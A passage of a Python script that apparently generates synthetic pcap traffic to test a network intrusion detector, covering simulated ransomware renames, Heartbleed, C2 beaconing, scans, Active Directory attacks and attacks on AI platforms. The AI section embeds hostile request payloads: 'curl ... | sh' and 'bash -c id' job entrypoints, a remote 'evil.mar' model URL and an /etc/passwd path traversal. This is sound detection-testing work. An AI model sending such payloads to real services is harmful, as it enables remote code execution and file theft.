    dirs = ["finance", "hr", "sales", "legal", "it", "ops"]
    s = Smb2Session(cap, v2, FILE_SERVER, "data", T0 + 760)
    for i in range(40):
        name = "%s\\doc_%02d.xlsx" % (dirs[i % 6], i)
        s.rename(s.create(name), name + ".lockd")
    for d in dirs:
        s.create("%s\\README_DECRYPT_FILES.txt" % d, disposition=2)
    s.close()
    cap.tick(T0 + 1800)
    cap.write(os.path.join(out, "killchain_story.pcap"))



# --------------------------------------------------------------------------- 27 Heartbleed 즉시 탐지(긴 연결)

def hb_enc_session_long(cap, src, dst, t, beats, gap):
    """hb_enc_session 과 같은 핸드셰이크 뒤 암호화된 하트비트를 gap 초 간격으로 보낸다(연결을 길게 유지)."""
    s = Tcp(cap, src, dst, 443)
    t = s.handshake(t)
    t = s.client_send(hb_client_hello(), t)
    exts = tls_ext(0x000F, b"\x01")
    body = b"\x03\x03" + rand_bytes(32) + b"\x00" + struct.pack(">H", 0x0035) + b"\x00" + struct.pack(">H", len(exts)) + exts
    t = s.server_send(tls_record(22, tls_hs(2, body) + tls_hs(14, b"")), t + 0.02)
    t = s.client_send(tls_record(22, tls_hs(16, rand_bytes(130)))
                      + tls_record(20, b"\x01") + tls_record(22, rand_bytes(64)), t + 0.01)
    t = s.server_send(tls_record(20, b"\x01") + tls_record(22, rand_bytes(64)), t + 0.01)
    for req, resp in beats:
        t = s.client_send(tls_record(24, rand_bytes(req)), t + gap)
        if resp:
            t = s.server_send(tls_record(24, rand_bytes(resp)), t + 0.01)
    return s.close(t + 0.05)


def gen_heartbleed_long(out):
    """연결을 10분 넘게 유지하는 Heartbleed. .147 첫 요청부터 16KB 응답(성공)이 30초마다 20회,
    .148 패치된 서버(응답 없음)에 30초마다 10회. 탐지는 연결 종료가 아니라 첫 유출(.147, 요청 1·응답 1)·
    응답 없는 요청 4번째(.148)에 나와야 한다."""
    cap = Capture()
    t = T0 + 1
    hb_enc_session_long(cap, "10.0.0.147", "10.0.60.37", t, [(64, 16448)] * 20, 30)
    hb_enc_session_long(cap, "10.0.0.148", "10.0.60.38", t + 5, [(64, None)] * 10, 30)
    cap.tick(T0 + 900)
    cap.write(os.path.join(out, "heartbleed_long.pcap"))



# --------------------------------------------------------------------------- 30 TLS 비커닝 / 31 원격 실행 / 32 머신 계정

SVCCTL = "367abb81-9844-35f1-ad32-98f038001003"
ATSVC = "1ff70682-0a51-30e8-076d-740be8cee98b"
ITASKSCHED = "86d35949-83c9-4044-b424-db363231fd0c"
IWBEMSERVICES = "9556dc99-828c-11cf-a37e-00aa003240c7"


def tls_sized_session(cap, src, dst, t, sni, up, down):
    """TLS 1.2 핸드셰이크 뒤 앱 데이터 up/down 바이트(레코드 하나씩)."""
    s = Tcp(cap, src, dst, 443)
    t = s.handshake(t)
    t = s.client_send(client_hello(sni), t)
    t = s.server_send(server_hello(), t + 0.02)
    t = s.client_send(tls_record(20, b"\x01") + tls_record(22, rand_bytes(40)), t + 0.01)
    t = s.server_send(tls_record(20, b"\x01") + tls_record(22, rand_bytes(40)), t + 0.01)
    t = s.client_send(tls_record(23, rand_bytes(up)), t + 0.01)
    t = s.server_send(tls_record(23, rand_bytes(down)), t + 0.05)
    return s.close(t + 0.01)


def gen_detect_gap(out):
    """TLS 비커닝: .200 30초마다 같은 크기 14회(탐지), .201 30초마다지만 응답 크기가 매번 크게 다름(미탐),
    .202 크기는 같지만 간격이 불규칙(미탐).
    원격 실행: .210 -> .211 svcctl CreateServiceW(서비스), .212 -> .213 atsvc NetrJobAdd(예약 작업),
    .214 -> .215 ITaskSchedulerService SchRpcRegisterTask(예약 작업), .216 -> .217 IWbemServices ExecMethod(WMI) 탐지 /
    .218 -> .219 svcctl OpenSCManagerW 와 IWbemServices ExecQuery(조회만) 미탐.
    머신 계정: .190 NTLM PC01$·PC02$ + Kerberos pc03$(탐지), .191 PC05$ 만 5회(미탐), .192 사용자 계정 3개(미탐)."""
    cap = Capture()
    t0 = T0 + 1
    for i in range(14):
        tls_sized_session(cap, "10.0.0.200", "93.184.215.160", t0 + 30 * i, "api.sync-check.net", 300, 1200)
    sizes = [400, 9000, 1500, 30000, 800, 12000, 2500, 45000, 600, 7000, 20000, 1100, 16000, 3000]
    for i, sz in enumerate(sizes):
        tls_sized_session(cap, "10.0.0.201", "93.184.215.161", t0 + 2 + 30 * i, "app.example.com", 300, sz)
    gaps = [5, 47, 13, 90, 22, 61, 8, 120, 35, 17, 75, 40, 9]
    t = t0 + 4
    tls_sized_session(cap, "10.0.0.202", "93.184.215.162", t, "news.example.org", 300, 1200)
    for g in gaps:
        t += g
        tls_sized_session(cap, "10.0.0.202", "93.184.215.162", t, "news.example.org", 300, 1200)
    t = T0 + 600
    t = dcom_call(cap, "10.0.0.210", "10.0.0.211", SVCCTL, 0x0c, t + 1, dport=49670)
    t = dcom_call(cap, "10.0.0.212", "10.0.0.213", ATSVC, 0x00, t + 1, dport=49671)
    t = dcom_call(cap, "10.0.0.214", "10.0.0.215", ITASKSCHED, 0x01, t + 1, dport=49672)
    t = dcom_call(cap, "10.0.0.216", "10.0.0.217", IWBEMSERVICES, 0x18, t + 1, dport=49673)
    t = dcom_call(cap, "10.0.0.218", "10.0.0.219", SVCCTL, 0x0f, t + 1, dport=49674)
    t = dcom_call(cap, "10.0.0.218", "10.0.0.219", IWBEMSERVICES, 0x14, t + 1, dport=49675)
    t = T0 + 640
    t = ntlm_smb_login(cap, "10.0.0.190", "10.0.0.5", "CORP", "PC01$", True, t + 1)
    t = ntlm_smb_login(cap, "10.0.0.190", "10.0.0.5", "CORP", "PC02$", True, t + 1)
    t = krb_logon_ok(cap, "10.0.0.190", "pc03$", t + 1)
    for i in range(5):
        t = ntlm_smb_login(cap, "10.0.0.191", "10.0.0.5", "CORP", "PC05$", True, t + 1)
    for u in ("alice", "bob", "carol"):
        t = ntlm_smb_login(cap, "10.0.0.192", "10.0.0.5", "CORP", u, True, t + 1)
    cap.tick(T0 + 1900)
    cap.write(os.path.join(out, "detect_gap.pcap"))



# --------------------------------------------------------------------------- 탐지 요약: 이어지는 공격을 한 사건으로

def gen_bruteforce_long(out):
    """.134 -> SSH 서버로 12초마다 인증 실패 세션(약 16분, 5분 창 3개 이상) -> SSH_Bruteforce 가 창마다 나오지만 한 사건.
    40분 쉬었다가 다시 5분 동안 25회 -> 새 사건."""
    cap = Capture()
    t = T0 + 1
    for _ in range(80):
        t = ssh_session(cap, "10.0.0.134", "10.0.60.23", t + 12)
    t += 40 * 60
    for _ in range(25):
        t = ssh_session(cap, "10.0.0.134", "10.0.60.23", t + 10)
    cap.tick(t + 700)
    cap.write(os.path.join(out, "bruteforce_long.pcap"))



# --------------------------------------------------------------------------- 01 포트 스캔 방식별 / 30 TLS 비커닝 지속 시간

def probe_tcp(cap, scanner, target, dport, flags, reply, t):
    """SYN 없는 TCP 탐침 1개와(있으면) 응답 1개."""
    sport = RNG.randint(40000, 60000)
    seq = RNG.randint(1, 2**31)
    cap.add(cap.l3(scanner, target) / TCP(sport=sport, dport=dport, flags=flags, seq=seq,
                                           ack=RNG.randint(1, 2**31) if "A" in flags else 0), t)
    if reply:
        cap.add(cap.l3(target, scanner) / TCP(sport=dport, dport=sport, flags=reply, seq=0, ack=seq), t + 0.001)


def probe_udp(cap, scanner, target, dport, closed, t):
    """빈 UDP 탐침. closed 면 ICMP 포트 도달 불가 응답."""
    from scapy.all import ICMP
    sport = RNG.randint(40000, 60000)
    probe = IP(src=scanner, dst=target) / UDP(sport=sport, dport=dport)
    cap.add(cap.l3(scanner, target) / UDP(sport=sport, dport=dport), t)
    if closed:
        cap.add(cap.l3(target, scanner) / ICMP(type=3, code=3) / bytes(probe)[:28], t + 0.001)


def gen_scan_types(out):
    """nmap 방식별 포트 스캔(포트 30개, 닫힌 포트는 RST·ICMP 응답): .240 FIN(-sF), .242 NULL(-sN), .244 Xmas(-sX),
    .246 ACK(-sA), .248 UDP(-sU) 탐지 / .250 UDP traceroute(33434~), .252 UDP 10포트(임계 미만),
    .254 캡처 시작 전부터 이어진 데이터 연결(SYN 없음, 페이로드 있음) 미탐."""
    cap = Capture()
    t = T0 + 1
    for scanner, target, flags, reply in (("10.0.1.240", "10.0.1.241", "F", "RA"), ("10.0.1.242", "10.0.1.243", "", "RA"),
                                          ("10.0.1.244", "10.0.1.245", "FPU", "RA"), ("10.0.1.246", "10.0.1.247", "A", "R")):
        for p in range(3000, 3030):
            probe_tcp(cap, scanner, target, p, flags, reply, t)
            t += 0.05
    for p in range(5000, 5030):
        probe_udp(cap, "10.0.1.248", "10.0.1.249", p, True, t)
        t += 0.05
    for p in range(33434, 33464):
        probe_udp(cap, "10.0.1.250", "10.0.1.251", p, True, t)
        t += 0.05
    for p in range(6000, 6010):
        probe_udp(cap, "10.0.1.252", "10.0.1.253", p, True, t)
        t += 0.05
    s = Tcp(cap, "10.0.1.254", "10.0.1.255", 8443)       # 중간부터 보인 연결: SYN 없이 데이터
    t = s.client_send(rand_bytes(600), t + 1)
    t = s.server_send(rand_bytes(900), t + 0.01)
    cap.tick(T0 + 700)
    cap.write(os.path.join(out, "scan_types.pcap"))


def gen_tls_beacon_long(out):
    """.204 60초마다 같은 크기 TLS 40회(39분, 탐지), .205 10초마다 같은 크기 60회(10분, 웹 페이지 분석 스크립트형, 미탐)."""
    cap = Capture()
    t0 = T0 + 1
    for i in range(40):
        tls_sized_session(cap, "10.0.0.204", "93.184.215.163", t0 + 60 * i, "cdn.health-sync.net", 300, 1200)
    for i in range(60):
        tls_sized_session(cap, "10.0.0.205", "93.184.215.164", t0 + 5 + 10 * i, "tt.analytics.example", 400, 900)
    cap.tick(T0 + 2700)
    cap.write(os.path.join(out, "tls_beacon_long.pcap"))



# --------------------------------------------------------------------------- 01 포트 스캔: 캡처 손실로 남은 응답만

def gen_scan_reverse(out):
    """.230 의 SYN 스캔에서 SYN 이 캡처되지 않고 피해 host .231 의 RST/ACK 응답만 30개 남은 경우
    (피해 host 의 닫힌 포트 -> 스캐너의 임시 포트). 피해 host 를 스캐너로 보면 안 된다."""
    cap = Capture()
    t = T0 + 1
    for p in range(20, 50):
        cap.add(cap.l3("10.0.1.231", "10.0.1.230") / TCP(sport=p, dport=RNG.randint(30000, 60000), flags="RA",
                                                          seq=0, ack=RNG.randint(1, 2**31)), t)
        t += 0.05
    cap.tick(T0 + 700)
    cap.write(os.path.join(out, "scan_reverse.pcap"))



# --------------------------------------------------------------------------- 33 AI 관련 위협

def gen_ai_threats(out):
    """AI 서비스 업로드: .260 chat.openai.com 으로 4MB x 3(탐지), .261 api.anthropic.com 작은 요청(미탐),
    .262 AI 아닌 사이트로 30MB(미탐).
    서버의 AI API: DB 서버 .270(1433 응답) -> api.openai.com(탐지), KDC .10(88/udp 응답) ->
    generativelanguage.googleapis.com(탐지), PC .272 -> api.openai.com(미탐), .270 -> www.example.com(미탐).
    AI 인프라 관리 API(.280): Ray 작업 제출(.281, 탐지)·조회(미탐), Ollama pull(.282, 탐지)·generate(미탐),
    TorchServe URL 등록(.283, 탐지), Jupyter 터미널(.284, 탐지), MLflow 경로 조작(.285, 탐지),
    외부 93.184.215.170 의 Ray 작업 제출(탐지, source=external)."""
    mb = 1000 * 1000
    cap = Capture()
    t = T0 + 1
    for _ in range(3):
        t = tls_session(cap, "10.0.2.60", "93.184.215.171", t + 5, sni="chat.openai.com", upload_skip=4 * mb)
    for _ in range(5):
        t = tls_session(cap, "10.0.2.61", "93.184.215.172", t + 5, sni="api.anthropic.com")
    t = tls_session(cap, "10.0.2.62", "93.184.215.173", t + 5, sni="www.example.com", upload_skip=30 * mb)
    t = tcp_established(cap, "10.0.0.50", "10.0.2.70", 1433, t + 5)
    t = krb_logon_ok(cap, "10.0.0.51", "user01", t + 5)
    t = tls_session(cap, "10.0.2.70", "93.184.215.174", t + 5, sni="api.openai.com")
    t = tls_session(cap, KDC, "93.184.215.175", t + 5, sni="generativelanguage.googleapis.com")
    t = tls_session(cap, "10.0.2.72", "93.184.215.174", t + 5, sni="api.openai.com")
    t = tls_session(cap, "10.0.2.70", "93.184.215.176", t + 5, sni="www.example.com")
    A = "10.0.2.80"
    reqs = [
        ("10.0.2.81", 8265, "POST", "/api/jobs/", b'{"entrypoint": "bash -c id"}'),
        ("10.0.2.81", 8265, "GET", "/api/jobs/", b""),
        ("10.0.2.82", 11434, "POST", "/api/pull", b'{"name": "llama3"}'),
        ("10.0.2.82", 11434, "POST", "/api/generate", b'{"model": "llama3", "prompt": "hi"}'),
        ("10.0.2.83", 8081, "POST", "/models?url=http://93.184.215.177/evil.mar&initial_workers=1", b""),
        ("10.0.2.84", 8888, "POST", "/api/terminals", b"{}"),
        ("10.0.2.85", 5000, "GET", "/ajax-api/2.0/mlflow/model-versions/get-artifact?path=..%2F..%2F..%2Fetc%2Fpasswd&name=m&version=1", b""),
        ("93.184.215.170", 8265, "POST", "/api/jobs/", b'{"entrypoint": "curl http://93.184.215.178/x | sh"}'),
    ]
    for src, dport, method, uri, body in reqs:
        s = Tcp(cap, src, A, dport)
        t = s.handshake(t + 2)
        head = "%s %s HTTP/1.1\r\nHost: %s:%d\r\nUser-Agent: python-requests/2.31\r\n" % (method, uri, A, dport)
        if body:
            head += "Content-Type: application/json\r\nContent-Length: %d\r\n" % len(body)
        t = s.client_send(head.encode() + b"\r\n" + body, t)
        t = s.server_send(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nContent-Type: application/json\r\n\r\n{}", t + 0.02)
        t = s.close(t + 0.01)
    cap.tick(T0 + 900)
    cap.write(os.path.join(out, "ai_threats.pcap"))


def gen_scan_rounds(out):
    """같은 스캐너의 여러 회차(CIC-IDS2017 Friday nmap 회차 재현): .90 -> .91 포트 30개를 20분 간격 3회(탐지 3),
    .92 의 445 호스트 스윕 30대를 20분 간격 2회(탐지 2). 임계만 쓰는 SumStats 가 epoch 마다 초기화돼야 회차마다 탐지한다."""
    cap = Capture()
    hosts = ["10.0.3.%d" % i for i in range(1, 31)]
    for k in range(3):
        t = T0 + 10 + k * 1200
        port_scan(cap, "10.0.2.90", "10.0.2.91", range(1000, 1030), t)
        if k < 2:
            host_scan(cap, "10.0.2.92", hosts, 445, t + 5)
        cap.tick(t + 600)
    cap.tick(T0 + 3000)
    cap.write(os.path.join(out, "scan_rounds.pcap"))


EFSRPC2 = "c681d488-d850-11d0-8c52-00c04fd90f7e"
NETDFS = "4fc742e0-4a10-11cf-8273-00aa004ae673"
SPOOLSS = "12345678-1234-abcd-ef00-0123456789ab"
FSRVP = "a8e0653c-2744-4389-a61d-7373df8b2292"
WINREG = "338cd001-2244-31f1-aaaa-900038001003"
NETLOGON = "12345678-1234-abcd-ef00-01234567cffb"
SRVSVC = "4b324fc8-1670-01d3-1278-5a47bf6ee188"
SAMR = "12345778-1234-abcd-ef00-0123456789ac"


def dce_calls(cap, src, dst, iface, opnums, t, dport):
    """한 TCP 연결에서 바인드 후 opnums 를 차례로 요청·응답."""
    s = Tcp(cap, src, dst, dport)
    t = s.handshake(t)
    t = s.client_send(dce_bind(iface), t)
    t = s.server_send(dce_bind_ack(), t + 0.002)
    for i, op in enumerate(opnums):
        t = s.client_send(dce_request(op, rand_bytes(80), call_id=2 + i), t + 0.002)
        t = s.server_send(dce_response(rand_bytes(40), call_id=2 + i), t + 0.005)
    return s.close(t + 0.01)


def gen_ad_attacks(out):
    """34 AD 공격(DCE-RPC). DC = KDC(10.0.0.10, Kerberos 응답으로 학습), 파일 서버 .50, 프린트 서버 .51, 서버 .52.
    강제 인증: .10 efsrpc2 EfsRpcOpenFileRaw -> DC, .11 netdfs NetrDfsAddStdRoot -> .50, .12 spoolss
    RpcRemoteFindFirstPrinterChangeNotificationEx -> DC, .14 FileServerVssAgent IsPathShadowCopied -> .50 (탐지) /
    .13 spoolss 같은 호출 -> 프린트 서버 .51(DC 아님), .15 netdfs NetrDfsManagerGetVersion -> .50 (미탐).
    하이브 저장: .20 winreg BaseRegSaveKey -> .52 (탐지) / .21 BaseRegQueryValue(미탐), .22 백업 에이전트(예외) BaseRegSaveKey(미탐).
    Zerologon: .30 netlogon NetrServerAuthenticate3 30회(연결 5개 x 6) -> DC (탐지), 이어서 DRSGetNCChanges(DCSync, 상관) /
    .31 2회(미탐).
    AD 정보 수집: .40 이 12대에 srvsvc NetrSessionEnum + samr SamrGetMembersInAlias (탐지), 이어서 .1 에 svcctl
    CreateServiceW(원격 서비스 생성, 상관) /
    .41 5대(미탐), .42 12대에 srvsvc NetrShareEnum(미탐)."""
    cap = Capture()
    t = T0 + 1
    t = krb_as_ok_to(cap, "10.0.5.99", KDC, "user01", t)
    p = 49700
    for src, dst, iface, ops in [
            ("10.0.5.10", KDC, EFSRPC2, [0x00]),
            ("10.0.5.11", "10.0.5.50", NETDFS, [0x0c]),
            ("10.0.5.12", KDC, SPOOLSS, [0x41]),
            ("10.0.5.13", "10.0.5.51", SPOOLSS, [0x41]),
            ("10.0.5.14", "10.0.5.50", FSRVP, [0x09]),
            ("10.0.5.15", "10.0.5.50", NETDFS, [0x00]),
            ("10.0.5.20", "10.0.5.52", WINREG, [0x14]),
            ("10.0.5.21", "10.0.5.52", WINREG, [0x11]),
            ("10.0.5.22", "10.0.5.52", WINREG, [0x14])]:
        p += 1
        t = dce_calls(cap, src, dst, iface, ops, t + 1, p)
    t = T0 + 120
    for _ in range(5):
        p += 1
        t = dce_calls(cap, "10.0.5.30", KDC, NETLOGON, [0x1a] * 6, t + 0.5, p)
    p += 1
    t = dce_calls(cap, "10.0.5.31", KDC, NETLOGON, [0x1a, 0x1a], t + 1, p)
    p += 1
    t = dce_calls(cap, "10.0.5.30", KDC, DRSUAPI, [3], t + 5, p)          # Zerologon 뒤 DCSync(상관)
    t = T0 + 200
    hosts = ["10.0.6.%d" % i for i in range(1, 13)]
    for h in hosts:
        t = dce_calls(cap, "10.0.5.40", h, SRVSVC, [0x0c], t + 1, 49800)
        t = dce_calls(cap, "10.0.5.40", h, SAMR, [0x21], t + 0.5, 49801)
    t = dce_calls(cap, "10.0.5.40", hosts[0], SVCCTL, [0x0c], t + 5, 49802)  # 수집 뒤 원격 서비스 생성(상관)
    for h in hosts[:5]:
        t = dce_calls(cap, "10.0.5.41", h, SRVSVC, [0x0c], t + 1, 49800)
    for h in hosts:
        t = dce_calls(cap, "10.0.5.42", h, SRVSVC, [0x0f], t + 1, 49800)
    cap.tick(T0 + 900)
    cap.write(os.path.join(out, "ad_attacks.pcap"))


def gen_story_meta(out):
    """공격 스토리 메타데이터 관측. .10 이 C2(93.184.215.181, cdn.update-check.net)로 30초 주기 비콘(탐지)·WinRM 3대
    확산(탐지, .21~.23) 뒤 .24 의 ADMIN$ 1대만 접근(확산 임계 미만, 관측). 확산 대상 .21 이 .25 에 svcctl
    OpenSCManagerW(조회, 탐지 아님, 관측). .11 은 같은 C2 에 3회만 접속(비콘 미탐, 같은 인프라 관측).
    .12·.13 은 흔한 사이트 www.example.com 접속(비교용, C2 와 무관)."""
    cap = Capture()
    c2, host = "93.184.215.181", "cdn.update-check.net"
    beacon(cap, "10.0.7.10", c2, host, T0 + 10, [30] * 13)
    t = T0 + 40
    for _ in range(3):
        t = http_get(cap, "10.0.7.11", c2, host, t + 37)
    t = T0 + 500
    for dst in ("10.0.7.21", "10.0.7.22", "10.0.7.23"):
        t = winrm_session(cap, "10.0.7.10", dst, t + 2)
    t = Smb2Session(cap, "10.0.7.10", "10.0.7.24", "ADMIN$", t + 30).close()
    t = dce_calls(cap, "10.0.7.21", "10.0.7.25", SVCCTL, [0x0f], t + 30, 49900)
    for src in ("10.0.7.12", "10.0.7.13"):
        t = http_get(cap, src, "93.184.215.182", "www.example.com", t + 5)
    cap.tick(T0 + 1500)
    cap.write(os.path.join(out, "story_meta.pcap"))


def gen_story_meta_base(out):
    """공격 스토리 관측의 평소 통신 제외. .10 이 C2(93.184.215.190, cdn.patch-sync.net)로 비콘(탐지).
    .10 -> .31 SSH 는 비콘 전부터 하던 접속(뺌), .10 -> .30 SSH 는 스토리 밖 .41~.43 도 하는 접속(뺌),
    .10 -> .32 ADMIN$ 은 처음 보는 접속(남김), .10 -> .33 svcctl 은 .41~.43 도 하지만 원격 실행류라 남김.
    .11·.41~.43 도 C2 에 1회씩 접속해 내부 host 다수가 붙는 목적지(관측만 host 는 수만). .53 은 다른 host 가
    조회한 도메인을 대신 조회하는 내부 리졸버(같은 인프라 목록에서 뺌)."""
    cap = Capture()
    c2, host = "93.184.215.190", "cdn.patch-sync.net"
    t = ssh_session(cap, "10.0.8.10", "10.0.8.31", T0 + 5)
    for i, src in enumerate(("10.0.8.41", "10.0.8.42", "10.0.8.43")):
        t = ssh_session(cap, src, "10.0.8.30", T0 + 20 + i * 10)
        t = dce_calls(cap, src, "10.0.8.33", SVCCTL, [0x0f], T0 + 60 + i * 10, 49910 + i)
    doms = {"10.0.8.41": ["news.daily-a.org", "mail.post-b.org"], "10.0.8.42": ["video.tube-c.net", "img.pic-d.net"],
            "10.0.8.43": ["shop.buy-e.com", "pay.card-f.com"], "10.0.8.10": [host, "news.daily-a.org"],
            "10.0.8.11": ["mail.post-b.org"]}
    t = T0 + 100
    for src, names in doms.items():
        for q in names:
            dns_exchange(cap, src, q, 0, t, "93.184.215.10")
            dns_exchange(cap, "10.0.8.53", q, 0, t + 0.01, "93.184.215.10")
            t += 3
    beacon(cap, "10.0.8.10", c2, host, T0 + 1200, [30] * 13)
    for i, src in enumerate(("10.0.8.11", "10.0.8.41", "10.0.8.42", "10.0.8.43")):
        http_get(cap, src, c2, host, T0 + 1215 + i * 20)
    t = ssh_session(cap, "10.0.8.10", "10.0.8.31", T0 + 1700)
    t = ssh_session(cap, "10.0.8.10", "10.0.8.30", t + 10)
    t = Smb2Session(cap, "10.0.8.10", "10.0.8.32", "ADMIN$", t + 30).close()
    t = dce_calls(cap, "10.0.8.10", "10.0.8.33", SVCCTL, [0x0f], t + 30, 49920)
    cap.tick(T0 + 2400)
    cap.write(os.path.join(out, "story_meta_base.pcap"))


def gen_story_meta_resolver(out):
    """공격 스토리 같은 인프라의 내부 DNS 서버 제외(자산 신호 service udp/53). .10 이 C2(93.184.215.191,
    cdn.relay-node.net)로 비콘(탐지), .11 은 C2 에 1회 접속(관측만). DNS_SERVER 는 .10·.11·.41~.43 의 질의에
    응답하고(서비스 신호) C2 이름 하나만 상위(10.0.9.1)에 대신 조회해, 도메인 기준(다른 host 조회의 절반 이상)으로는
    리졸버로 보이지 않는다. 그 이름 조회 기록만 빼고, 같은 서버가 C2 에 직접 한 HTTP 접속은 남긴다."""
    cap = Capture()
    c2, host = "93.184.215.191", "cdn.relay-node.net"
    t = T0 + 10
    names = {"10.0.9.41": ["a.blue-one.org", "b.green-two.org"], "10.0.9.42": ["c.red-three.net", "d.gold-four.net"],
             "10.0.9.43": ["e.gray-five.com", "f.pink-six.com"], "10.0.9.10": [host], "10.0.9.11": [host]}
    for src, qs in names.items():
        for q in qs:
            dns_exchange(cap, src, q, 0, t, c2 if q == host else "93.184.215.20")
            t += 3
    qid = RNG.randint(1, 65535)
    cap.add(cap.l3(DNS_SERVER, "10.0.9.1") / UDP(sport=40053, dport=53) / DNS(id=qid, rd=1, qd=DNSQR(qname=host)), t)
    cap.add(cap.l3("10.0.9.1", DNS_SERVER) / UDP(sport=53, dport=40053) / DNS(
        id=qid, qr=1, rd=1, ra=1, qd=DNSQR(qname=host), an=DNSRR(rrname=host, type="A", ttl=60, rdata=c2)), t + 0.002)
    beacon(cap, "10.0.9.10", c2, host, T0 + 300, [30] * 13)
    http_get(cap, "10.0.9.11", c2, host, T0 + 320)
    http_get(cap, DNS_SERVER, c2, host, T0 + 340)
    cap.tick(T0 + 1200)
    cap.write(os.path.join(out, "story_meta_resolver.pcap"))


def gen_story_meta_active(out):
    """공격 스토리 같은 인프라의 흔한 목적지 분모. 외부로 접속한 내부 host 는 .10~.15 의 6대이고, C2(93.184.215.192,
    cdn.sync-mirror.net)에 그중 5대가 붙는다(.10 비콘 탐지, .11~.14 1회씩). IPv6 링크 로컬 주소 6개는 SSDP·mDNS
    멀티캐스트(ff02::c, ff02::fb)만 보낸다. Zeek 는 IPv6 멀티캐스트를 사설 대역으로 보지 않아 흐름 요약(경계)에 남지만
    접속이 아니므로 분모에 넣지 않는다(넣으면 12대 중 5대라 흔한 목적지로 보지 않게 됨)."""
    from scapy.all import IPv6
    cap = Capture()
    c2, host = "93.184.215.192", "cdn.sync-mirror.net"
    for i in range(51, 57):
        src = "fe80::10:%x" % i
        eth = Ether(src="02:00:00:00:10:%02x" % i, dst="33:33:00:00:00:0c")
        cap.add(eth / IPv6(src=src, dst="ff02::c") / UDP(sport=50000 + i, dport=1900) / Raw(b"M-SEARCH * HTTP/1.1\r\nHOST: [ff02::c]:1900\r\n\r\n"), T0 + i)
        eth = Ether(src="02:00:00:00:10:%02x" % i, dst="33:33:00:00:00:fb")
        cap.add(eth / IPv6(src=src, dst="ff02::fb") / UDP(sport=5353, dport=5353) / DNS(qd=DNSQR(qname="_ipp._tcp.local", qtype="PTR")), T0 + i + 0.5)
    beacon(cap, "10.0.10.10", c2, host, T0 + 300, [30] * 13)
    for i, src in enumerate(("10.0.10.11", "10.0.10.12", "10.0.10.13", "10.0.10.14")):
        http_get(cap, src, c2, host, T0 + 320 + i * 20)
    http_get(cap, "10.0.10.15", "93.184.215.30", "www.plain-site.org", T0 + 420)
    cap.tick(T0 + 1200)
    cap.write(os.path.join(out, "story_meta_active.pcap"))


def gen_report_assets(out):
    """통합 리포트 자산 표(자산 신호 모드)의 MAC·OS·서비스. .10 은 Windows 브라우저 User-Agent 로 외부 HTTP(OS 힌트),
    .20 은 445/tcp 에 응답(서비스), 라우터 .1 과 그 뒤의 10.0.12.5 는 같은 MAC(라우터 추정으로 표시)."""
    router_mac = "02:00:0a:00:0b:01"

    class MacCapture(Capture):
        def l3(self, src, dst):
            m = {"10.0.12.5": router_mac}
            return Ether(src=m.get(src, mac_of(src)), dst=m.get(dst, mac_of(dst))) / IP(src=src, dst=dst)

    cap = MacCapture()
    s = Tcp(cap, "10.0.11.10", "93.184.215.40", 80)
    t = s.handshake(T0 + 10)
    t = s.client_send(b"GET / HTTP/1.1\r\nHost: www.plain-news.org\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                      b"AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36\r\n\r\n", t)
    t = s.server_send(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nContent-Type: text/plain\r\n\r\nok", t + 0.05)
    t = s.close(t + 0.01)
    t = tcp_established(cap, "10.0.11.10", "10.0.11.20", 445, t + 5)
    t = tcp_established(cap, "10.0.12.5", "10.0.11.20", 445, t + 5)
    t = tcp_established(cap, "10.0.11.10", "10.0.11.1", 22, t + 5)
    cap.tick(T0 + 300)
    cap.write(os.path.join(out, "report_assets.pcap"))


def gen_report_assets_routed(out):
    """통합 리포트 자산 표의 라우팅 뒤 구간. 라우터 뒤 host 12대(10.0.20.1~12)가 라우터 MAC 하나로 보이며 서버 .20 에
    접속하고(라우터 MAC, 표 위 요약), 이중화 VIP 두 주소 .30·.31 은 MAC 하나를 나눠 쓴다(공유로만 표시)."""
    router_mac, vip_mac = "02:00:0a:00:0e:01", "02:00:0a:00:0e:fe"
    behind = ["10.0.20.%d" % i for i in range(1, 13)]
    macs = dict({ip: router_mac for ip in behind}, **{"10.0.14.30": vip_mac, "10.0.14.31": vip_mac})

    class MacCapture(Capture):
        def l3(self, src, dst):
            return Ether(src=macs.get(src, mac_of(src)), dst=macs.get(dst, mac_of(dst))) / IP(src=src, dst=dst)

    cap = MacCapture()
    t = T0 + 10
    for src in behind + ["10.0.14.30", "10.0.14.31"]:
        t = tcp_established(cap, src, "10.0.14.20", 445, t + 2)
    cap.tick(T0 + 300)
    cap.write(os.path.join(out, "report_assets_routed.pcap"))


def gen_mds_agent(out):
    """자산 식별 AhnLab MDS Agent. MDS 장비 .5 에 .10 은 8291·8293/tcp 두 포트로 연결(에이전트), .11 은
    50007/tcp 하나만(포트 하나라 기본 규칙으로는 아님, mds_servers 지정 시 에이전트), .12 는 다른 장비 .99 의
    8291/tcp 하나만(MikroTik Winbox 류, 아님), .13 은 .5 의 8291·8293 에 응답 없이 거부만(연결 성립 아님)."""
    cap = Capture()
    t = T0 + 10
    t = tcp_established(cap, "10.0.30.10", "10.0.30.5", 8291, t)
    t = tcp_established(cap, "10.0.30.10", "10.0.30.5", 8293, t + 2)
    t = tcp_established(cap, "10.0.30.11", "10.0.30.5", 50007, t + 2)
    t = tcp_established(cap, "10.0.30.12", "10.0.30.99", 8291, t + 2)
    t = Tcp(cap, "10.0.30.13", "10.0.30.5", 8291).rejected(t + 2)
    t = Tcp(cap, "10.0.30.13", "10.0.30.5", 8293).rejected(t + 2)
    cap.tick(T0 + 300)
    cap.write(os.path.join(out, "mds_agent.pcap"))


# --------------------------------------------------------------------------- 10/12/14 명시적 프록시 경유 유출

def proxy_upload(cap, src, proxy, t, target, sni=None, upload=0, pport=3128, connect=True):
    """PC -> 프록시 연결 하나. connect=True 면 CONNECT 호스트:443 -> 200 -> TLS(SNI) 뒤 upload 바이트 업로드,
    False 면 해석할 수 없는 데이터만(첫 요청을 못 본 프록시 연결 모사: 목적지 이름을 모름)."""
    s = Tcp(cap, src, proxy, pport)
    t = s.handshake(t)
    if not connect:
        t = s.client_send(rand_bytes(300), t)
        t = s.client_send(rand_bytes(300), t + 1, skip=upload)
        return s.close(t + 0.01)
    if connect:
        req = "CONNECT %s:443 HTTP/1.1\r\nHost: %s:443\r\nUser-Agent: Mozilla/5.0\r\nProxy-Connection: keep-alive\r\n\r\n" % (target, target)
        t = s.client_send(req.encode(), t)
